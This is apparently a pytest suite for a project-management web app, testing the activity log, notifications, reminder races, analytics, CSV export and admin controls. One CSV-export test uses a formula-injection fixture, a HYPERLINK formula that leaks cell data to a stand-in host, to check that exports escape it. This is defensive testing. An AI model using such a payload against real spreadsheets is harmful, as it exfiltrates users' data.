"""FR-17 Activity log, FR-20 Notifications, FR-21 Analytics & export, FR-22 Administration."""
import codecs
import csv
import io
import logging
import re
import threading
from collections import Counter
from datetime import date, datetime, timedelta

import pytest
from sqlalchemy import select, text

import repositories
from extensions import db
from models import ActivityLog, Notification, Role, Task
from services import (activity_service, admin_service, analytics_service, auth_service, project_service,
                      stage_service, task_service)
from services.errors import PermissionDenied
from conftest import PASSWORD, Browser, database_indexes, login


def actions(project):
    return [a.action for a in sorted(project.activities, key=lambda a: a.id)]


def test_changes_that_change_nothing_are_not_logged(team):
    """Regression: saving unchanged settings or stages, giving a member the role they have, and archiving what
    is already archived each wrote an immutable "updated" / "changed" / "archived" entry."""
    project, admin, member = team["project"], team["admin"], team["member"]
    todo, doing, _done = sorted(project.stages, key=lambda s: s.position)
    project_service.update_project(admin, project, project.name, "Line one\nLine two", project.key, project.color)
    task = task_service.create_task(member, project, "Steady")
    logged = len(actions(project))

    project_service.update_project(admin, project, project.name, "Line one\r\nLine two", project.key, project.color)
    stage_service.update_stage(admin, project, todo.id, todo.name, "", False)
    stage_service.update_stage(admin, project, doing.id, doing.name, "5", False)
    project_service.change_role(admin, project, member.id, Role.MEMBER)
    task_service.update_task(member, task, "Steady", "", "medium", None, [], [])
    task_service.set_archived(member, task, False)
    assert len(actions(project)) == logged

    for archive in (lambda: task_service.set_archived(member, task, True),
                    lambda: project_service.set_archived(admin, project, True)):
        archive()
        archive()                                    # a double click, or a stale tab clicked again
    project_service.set_archived(admin, project, False)
    stage_service.update_stage(admin, project, todo.id, "Backlog", "", False)
    project_service.change_role(admin, project, member.id, Role.VIEWER)
    assert actions(project)[logged:] == ["task.archived", "project.archived", "project.restored",
                                         "stage.updated", "member.role_changed"]


def test_every_change_is_logged(team):
    project, owner = team["project"], team["owner"]
    task = task_service.create_task(owner, project, "Logged")
    done = next(s for s in project.stages if s.is_done)
    task_service.move_task(owner, task, done.id, 0)
    task_service.add_comment(owner, task, "Done!")
    log = actions(project)
    assert log[0] == "project.created"
    assert log.count("member.added") == 3
    assert log[-3:] == ["task.created", "task.moved", "comment.created"]
    moved = next(a for a in project.activities if a.action == "task.moved")
    assert moved.summary == "moved WEB-1 from To Do to Done" and moved.actor == owner


def test_activity_filters_and_pagination(app, team):
    project, member = team["project"], team["member"]
    for i in range(35):
        task_service.create_task(member, project, f"Task {i}")
    page = activity_service.project_activity(project, category="task", actor_id=str(member.id))
    assert page.total == 35 and len(page.items) == app.config["ACTIVITY_PAGE_SIZE"]
    assert (page.page, page.pages, page.has_prev, page.has_next, page.next_num) == (1, 2, False, True, 2)
    last = activity_service.project_activity(project, category="task", actor_id=str(member.id), page=2)
    assert (len(last.items), last.has_prev, last.prev_num, last.has_next, last.next_num) == (5, True, 1, False, None)
    assert activity_service.project_activity(project, category="member").total == 3


def test_the_person_filter_offers_former_members_whose_entries_the_log_keeps(client, team):
    """Regression (FR-17, FR-05): the Person filter listed only current members, so the entries of someone who
    had left could not be picked out, and a link filtered by them showed "Everyone"."""
    project, owner, admin, member, viewer = (team[key] for key in ("project", "owner", "admin", "member", "viewer"))
    task_service.create_task(member, project, "Mia's work")
    project_service.remove_member(member, project, member.id)      # Mia leaves
    project_service.remove_member(owner, project, viewer.id)       # Victor, who did nothing, is removed
    login(client, owner.email)
    html = client.get(f"/projects/{project.id}/activity?actor={member.id}").get_data(as_text=True)
    person = re.search(r'<select[^>]*name="actor"[^>]*>(.*?)</select>', html, re.S).group(1)
    current, _, former = person.partition('<optgroup label="Former members">')

    def options(part):
        return re.findall(r'<option value="(\d+)" ?(selected)?>([^<]+)</option>', part)

    assert options(current) == [(str(owner.id), "", "Olivia Owner"), (str(admin.id), "", "Adam Admin")]
    assert options(former) == [(str(member.id), "selected", "Mia Member")]
    assert "2 events" in html                                       # her task, and that she left


def test_notifications_read_flow(team):
    project, owner, member = team["project"], team["owner"], team["member"]
    task_service.create_task(owner, project, "For Mia", assignee_ids=[member.id])
    assert activity_service.unread_count(member) == 2            # invited + assigned
    first = activity_service.notifications_for(member)[0]
    activity_service.mark_read(member, first.id)
    assert activity_service.unread_count(member) == 1
    activity_service.mark_read(member)
    assert activity_service.unread_count(member) == 0


def test_unread_notifications_list(team):
    project, owner, member = team["project"], team["owner"], team["member"]
    task_service.create_task(owner, project, "For Mia", assignee_ids=[member.id])
    invited = next(n for n in activity_service.notifications_for(member) if n.kind == "invited")
    activity_service.mark_read(member, invited.id)
    assert [n.kind for n in activity_service.notifications_for(member, unread_only=True)] == ["assigned"]


def test_a_notification_about_being_added_to_a_project_links_to_it(client, team):
    """Regression (UC-22: a notification links to its task or project): "added you to" was plain text, so the new
    member could not open the project from the inbox."""
    project, member = team["project"], team["member"]
    task = task_service.create_task(team["owner"], project, "For Mia", assignee_ids=[member.id])
    login(client, member.email)
    html = client.get("/notifications").get_data(as_text=True)
    assert f'<a href="/projects/{project.id}">Olivia Owner added you to Website Relaunch</a>' in html
    assert f'<a href="/projects/{project.id}?task={task.id}">Olivia Owner assigned you to WEB-1' in html


def test_no_self_notification(project, owner):
    task_service.create_task(owner, project, "Mine", assignee_ids=[owner.id])
    assert "assigned" not in [n.kind for n in owner.notifications]


def test_due_reminders_created_once(team):
    project, owner, member = team["project"], team["owner"], team["member"]
    task_service.create_task(owner, project, "Due", due_date=date.today().isoformat(), assignee_ids=[member.id])
    task_service.create_task(owner, project, "Far", due_date=(date.today() + timedelta(days=30)).isoformat(),
                             assignee_ids=[member.id])
    assert activity_service.generate_due_reminders(member) == 1
    assert activity_service.generate_due_reminders(member) == 0


def test_due_reminders_are_created_in_task_order(team):
    """One Home visit adds the reminders in task order, so the Inbox (newest first) shows the latest task first."""
    project, owner, member = team["project"], team["owner"], team["member"]
    for title, days in (("Later", 2), ("Late", -1), ("Today", 0)):
        task_service.create_task(owner, project, title, due_date=(date.today() + timedelta(days=days)).isoformat(),
                                 assignee_ids=[member.id])
    assert activity_service.generate_due_reminders(member) == 3
    inbox = activity_service.notifications_for(member)
    assert [n.task.title for n in inbox if n.kind == "due_soon"] == ["Today", "Late", "Later"]


def test_the_inbox_labels_reminders_as_reminders_also_once_overdue(client, team):
    """Every reminder was stored as a "due_soon" notification and labelled "Due soon", also "WEB-1 “Migrate blog
    posts” is overdue". The label now names neither state; the kind stays what the one-reminder index counts."""
    project, owner, member = team["project"], team["owner"], team["member"]
    task_service.create_task(owner, project, "Migrate blog posts", assignee_ids=[member.id],
                             due_date=(date.today() - timedelta(days=1)).isoformat())
    activity_service.generate_due_reminders(member)
    login(client, member.email)
    html = client.get("/notifications").get_data(as_text=True)
    assert "WEB-1 “Migrate blog posts” is overdue" in html
    assert "Due date reminder · Website Relaunch" in html and "Due soon" not in html
    assert "Assigned · Website Relaunch" in html


def test_the_database_keeps_one_due_reminder_per_user_and_task(team):
    """Regression: nothing stopped a second reminder about the same task. Other kinds may repeat: every new
    comment notifies the assignees again."""
    project, owner, member = team["project"], team["owner"], team["member"]
    task = task_service.create_task(owner, project, "Due")

    def notify(kind):
        db.session.add(Notification(user_id=member.id, project_id=project.id, task_id=task.id, kind=kind,
                                    message=kind))
        repositories.flush()

    for kind in ("commented", "commented", "due_soon"):
        notify(kind)
    with pytest.raises(repositories.DuplicateError):
        notify("due_soon")
    db.session.rollback()


def test_a_reminder_that_a_simultaneous_home_load_added_is_not_added_again(team, monkeypatch):
    """Regression: a Home load that had found no reminder added one even when a concurrent load had added it
    meanwhile. Now the second insert adds nothing and is not counted."""
    project, owner, member = team["project"], team["owner"], team["member"]
    task_service.create_task(owner, project, "Due", due_date=date.today().isoformat(), assignee_ids=[member.id])
    assert activity_service.generate_due_reminders(member) == 1
    monkeypatch.setattr(repositories.notifications, "task_ids", lambda user, kind: set())  # read before that commit
    assert activity_service.generate_due_reminders(member) == 0
    assert [n.kind for n in activity_service.notifications_for(member)].count("due_soon") == 1


def test_simultaneous_home_loads_remind_of_each_task_once(file_app, monkeypatch):
    """Regression (FR-14: at most once per task): Home looked for the reminders and added the missing ones
    afterwards, so tabs that opened Home at the same moment each added all of them."""
    tabs = 4
    with file_app.app_context():
        owner = auth_service.register("Olivia Owner", "owner@lanes.test", PASSWORD)
        mia = auth_service.register("Mia Member", "member@lanes.test", PASSWORD)
        project = project_service.create_project(owner, "Website Relaunch", key="WEB")
        project_service.add_member(owner, project, mia.email, Role.MEMBER)
        for days in (-1, 0, 2):  # overdue, due today, due in two days
            task_service.create_task(owner, project, f"Due in {days} days", assignee_ids=[mia.id],
                                     due_date=(date.today() + timedelta(days=days)).isoformat())
    browsers = [Browser(file_app, file_app.response_class, use_cookies=True) for _ in range(tabs)]
    for browser in browsers:
        login(browser, "member@lanes.test")
    all_looked = threading.Barrier(tabs, timeout=10)
    task_ids = repositories.notifications.task_ids

    def look_then_wait(user, kind):  # every tab has looked for Mia's reminders before any tab adds one
        reminded = task_ids(user, kind)
        all_looked.wait()
        return reminded

    monkeypatch.setattr(repositories.notifications, "task_ids", look_then_wait)
    statuses = []
    threads = [threading.Thread(target=lambda tab=browser: statuses.append(tab.get("/home").status_code))
               for browser in browsers]
    for thread in threads:
        thread.start()
    for thread in threads:
        thread.join()
    assert statuses == [200] * tabs
    with file_app.app_context():
        reminded = db.session.scalars(select(Notification.task_id).where(Notification.kind == "due_soon"))
        assert sorted(Counter(reminded).values()) == [1, 1, 1]


def test_create_schema_adds_the_reminder_index_and_reminders_work_until_it_can(team, caplog):
    """Upgrading: the start-up schema step creates the index. Duplicates left by the old race keep it out with a
    warning; reminders still work meanwhile, and once the duplicates are removed with the statement in
    deployment/DEPLOYMENT.md, the next start creates it."""
    project, owner, member = team["project"], team["owner"], team["member"]
    due = date.today().isoformat()
    first = task_service.create_task(owner, project, "First", due_date=due, assignee_ids=[member.id])
    with db.engine.begin() as connection:
        connection.exec_driver_sql("DROP INDEX uq_notifications_one_reminder")
    db.session.add_all(Notification(user_id=member.id, project_id=project.id, task_id=first.id, kind="due_soon",
                                    message="WEB-1 is due today") for _ in range(2))
    db.session.commit()
    with caplog.at_level(logging.WARNING, logger="repositories.base"):
        repositories.create_schema()
    assert "uq_notifications_one_reminder was not created" in caplog.text
    task_service.create_task(owner, project, "Second", due_date=due, assignee_ids=[member.id])
    assert activity_service.generate_due_reminders(member) == 1

    db.session.execute(text("DELETE FROM notifications WHERE kind = 'due_soon' AND id NOT IN "
                            "(SELECT MIN(id) FROM notifications WHERE kind = 'due_soon' GROUP BY user_id, task_id)"))
    db.session.commit()
    repositories.create_schema()
    assert "uq_notifications_one_reminder" in database_indexes()
    reminded = db.session.scalars(select(Notification.task_id).where(Notification.kind == "due_soon"))
    assert sorted(Counter(reminded).values()) == [1, 1]


def test_project_stats(team):
    project, owner = team["project"], team["owner"]
    done = next(s for s in project.stages if s.is_done)
    a = task_service.create_task(owner, project, "A", priority="high")
    task_service.create_task(owner, project, "B", due_date=(date.today() - timedelta(days=1)).isoformat())
    task_service.move_task(owner, a, done.id, 0)
    stats = analytics_service.project_stats(project)
    assert (stats["total"], stats["done"], stats["overdue"], stats["completion"]) == (2, 1, 1, 50)
    assert stats["throughput"][-1]["count"] == 1
    assert sum(d["count"] for d in stats["activity"]) == len(actions(project))


def _completion_shown(client, project) -> tuple[str, str, str]:
    """The completion percentage on Home's project card, its bar's state class, and Insights' ring."""
    home = client.get("/home").get_data(as_text=True)
    insights = client.get(f"/projects/{project.id}/insights").get_data(as_text=True)
    return (re.search(r'<span class="pct">(\d+)% done</span>', home).group(1),
            re.search(r'<div class="progress ?(\w*)">', home).group(1),
            re.search(r'<div class="ring" style="--p: (\d+)">', insights).group(1))


def _add_tasks(project, owner, stage, count: int, first_number: int = 1) -> None:
    db.session.add_all(Task(project_id=project.id, stage_id=stage.id, number=n, title=f"Task {n}", position=n,
                            created_by_id=owner.id) for n in range(first_number, first_number + count))
    db.session.commit()


def test_completion_shows_100_percent_only_when_every_task_is_done(logged_in, project, owner):
    """Regression (FR-19, FR-21): the percentage was rounded to the nearest whole number, so with 199 of 200 tasks
    done Home showed "100% done" with a full green bar and Insights a full ring while a task was still open."""
    todo, _doing, done = sorted(project.stages, key=lambda s: s.position)
    _add_tasks(project, owner, done, 199)
    last = Task(project_id=project.id, stage_id=todo.id, number=200, title="The last one", created_by_id=owner.id)
    db.session.add(last)
    db.session.commit()
    assert _completion_shown(logged_in, project) == ("99", "", "99")
    task_service.move_task(owner, last, done.id)
    assert _completion_shown(logged_in, project) == ("100", "ok", "100")


def test_completion_shows_0_percent_only_when_no_task_is_done(logged_in, project, owner):
    """Regression: rounded down, 1 done task of 101 to 199 showed "0% done", an empty bar and an
    empty ring next to "Completed 1" (rounded to the nearest, as before this fix, from 201 tasks on)."""
    todo, _doing, done = sorted(project.stages, key=lambda s: s.position)
    _add_tasks(project, owner, todo, 150)
    assert _completion_shown(logged_in, project) == ("0", "", "0")
    _add_tasks(project, owner, done, 1, first_number=151)
    assert _completion_shown(logged_in, project) == ("1", "", "1")
    assert analytics_service.project_stats(project)["done"] == 1


def test_insights_count_days_and_weeks_in_utc_like_the_timestamps(team, monkeypatch):
    """Regression: the charts' days and weeks came from the server's local date while the timestamps are UTC. On a server
    ahead of UTC, just after its midnight, the latest events and completions fell outside the last day and week
    shown. The first day also began at midnight plus the microseconds of the current time."""
    project, owner = team["project"], team["owner"]
    done = next(s for s in project.stages if s.is_done)
    task = task_service.create_task(owner, project, "Shipped on Sunday night")
    task_service.move_task(owner, task, done.id)
    task.completed_at = datetime(2025, 3, 9, 23, 0)                    # Sunday, 23:00 UTC
    moments = (datetime(2025, 3, 9, 23, 0),                             # Sunday night: the last day shown
               datetime(2025, 2, 24),                                   # midnight starting the first day shown
               datetime(2025, 2, 23, 23, 59))                           # the day before: not shown
    db.session.add_all(ActivityLog(project_id=project.id, actor_id=owner.id, action="task.updated",
                                   entity_type="task", summary="edited", created_at=moment) for moment in moments)
    db.session.commit()

    class ServerDate(date):  # the server's clock is two hours ahead of UTC, where it is Monday already
        @classmethod
        def today(cls):
            return date(2025, 3, 10)

    monkeypatch.setattr(analytics_service, "utcnow", lambda: datetime(2025, 3, 9, 23, 30, 0, 500000))
    monkeypatch.setattr(analytics_service, "date", ServerDate, raising=False)  # nothing may ask for the local date
    stats = analytics_service.project_stats(project)
    days = stats["activity"]
    assert (len(days), days[0], days[-1]) == (14, {"label": "Mon 24", "count": 1}, {"label": "Sun 9", "count": 1})
    assert sum(day["count"] for day in days) == 2                      # not the one from before Feb 24
    assert stats["throughput"][-1] == {"label": "Mar 3", "count": 1}


def test_reminders_and_charts_write_dates_like_the_rest_of_the_pages(logged_in, team, monkeypatch):
    """Reminders and the weekly chart wrote dates with strftime("%b %d"), "Dec 06" and "Nov 02", while the cards,
    My tasks and Search show "Dec 6"; they now share one short date."""
    project, owner = team["project"], team["owner"]

    class Today(date):
        @classmethod
        def today(cls):
            return date(2026, 3, 1)

    monkeypatch.setattr(activity_service, "date", Today)
    task_service.create_task(owner, project, "Launch", due_date="2026-03-03", assignee_ids=[team["member"].id])
    activity_service.generate_due_reminders(team["member"])
    reminder = next(n for n in team["member"].notifications if n.kind == Notification.DUE_SOON)
    assert reminder.message == "WEB-1 “Launch” is due Mar 3"
    monkeypatch.setattr(analytics_service, "utcnow", lambda: datetime(2026, 3, 4, 12))
    stats = analytics_service.project_stats(project)
    assert [week["label"] for week in stats["throughput"]] == ["Jan 26", "Feb 2", "Feb 9", "Feb 16", "Feb 23", "Mar 2"]
    assert [day["label"] for day in stats["activity"]][-4:] == ["Sun 1", "Mon 2", "Tue 3", "Wed 4"]
    insights = logged_in.get(f"/projects/{project.id}/insights").get_data(as_text=True)
    assert "<span>Mar 2</span>" in insights and "<span>4</span>" in insights


def test_csv_export(logged_in, project, owner):
    task_service.create_task(owner, project, "Export, me", assignee_ids=[owner.id])
    response = logged_in.get(f"/projects/{project.id}/export.csv")
    assert response.status_code == 200 and response.mimetype == "text/csv"
    rows = list(csv.reader(io.StringIO(response.data.decode("utf-8-sig"))))
    assert rows[0] == analytics_service.CSV_HEADER == ["Code", "Title", "Stage", "Priority", "Assignees", "Labels",
                                                       "Due date", "Created", "Completed", "Archived", "Estimate"]
    assert rows[1][:3] == ["WEB-1", "Export, me", "To Do"]


def test_csv_cells_that_spreadsheets_would_run_as_formulas_are_exported_as_text(logged_in, project, owner,
                                                                                 make_user):
    """Regression: titles and names went into the file as typed, so a task titled =HYPERLINK(...) became a live formula
    in the spreadsheet of whoever exported the project. And without a byte-order mark Excel read the UTF-8 file
    in the local code page and showed "José" as "JosÃ©"."""
    jose, formula_name = make_user("José Núñez", "jose@lanes.test"), make_user("@SUM(1+1)", "sum@lanes.test")
    for user in (jose, formula_name):
        project_service.add_member(owner, project, user.email, Role.MEMBER)
    todo = next(s for s in project.stages if s.name == "To Do")
    stage_service.update_stage(owner, project, todo.id, "-2+3")
    label = stage_service.add_label(owner, project, "+cmd", "#5b6870")
    formula = '=HYPERLINK("https://evil.example/?leak="&A1,"Open")'
    task_service.create_task(owner, project, formula, todo.id, assignee_ids=[jose.id, formula_name.id],
                             label_ids=[label.id])
    task_service.create_task(owner, project, "Plain", todo.id, assignee_ids=[jose.id])
    for title in ("\t=1+1", "\r=1+1"):  # the forms strip both, but rows written another way may start so
        task_service.create_task(owner, project, "Placeholder", todo.id).title = title
    db.session.commit()

    response = logged_in.get(f"/projects/{project.id}/export.csv")
    assert response.data.startswith(codecs.BOM_UTF8) and response.content_type == "text/csv; charset=utf-8"
    rows = list(csv.reader(io.StringIO(response.data.decode("utf-8-sig"))))
    assert rows[0] == analytics_service.CSV_HEADER
    by_code = {row[0]: row[1:6] for row in rows[1:]}
    assert by_code["WEB-1"] == ["'" + formula, "'-2+3", "medium", "'@SUM(1+1); José Núñez", "'+cmd"]
    assert by_code["WEB-2"] == ["Plain", "'-2+3", "medium", "José Núñez", ""]
    assert [by_code[code][0] for code in ("WEB-3", "WEB-4")] == ["'\t=1+1", "'\r=1+1"]


def test_admin_functions(make_user):
    admin, user = make_user(), make_user()
    assert admin.is_admin
    with pytest.raises(PermissionDenied):
        admin_service.list_users(user)
    admin_service.set_active(admin, user.id, False)
    assert not user.is_active_account
    admin_service.set_admin(admin, user.id, True)
    assert user.is_admin
    with pytest.raises(PermissionDenied):
        admin_service.set_active(admin, admin.id, False)        # cannot lock yourself out
    assert admin_service.system_stats(admin)["users"] == 2


def test_admin_reactivate_account_http_updates_stored_state(client, make_user):
    admin, user = make_user(), make_user()
    admin_service.set_active(admin, user.id, False)
    assert not user.is_active_account

    login(client, admin.email)
    response = client.post(
        f"/admin/users/{user.id}/active",
        data={"active": "1"},
        follow_redirects=True,
    )
    assert response.status_code == 200

    db.session.expire_all()
    refreshed = db.session.get(type(user), user.id)
    assert refreshed is not None and refreshed.is_active_account is True
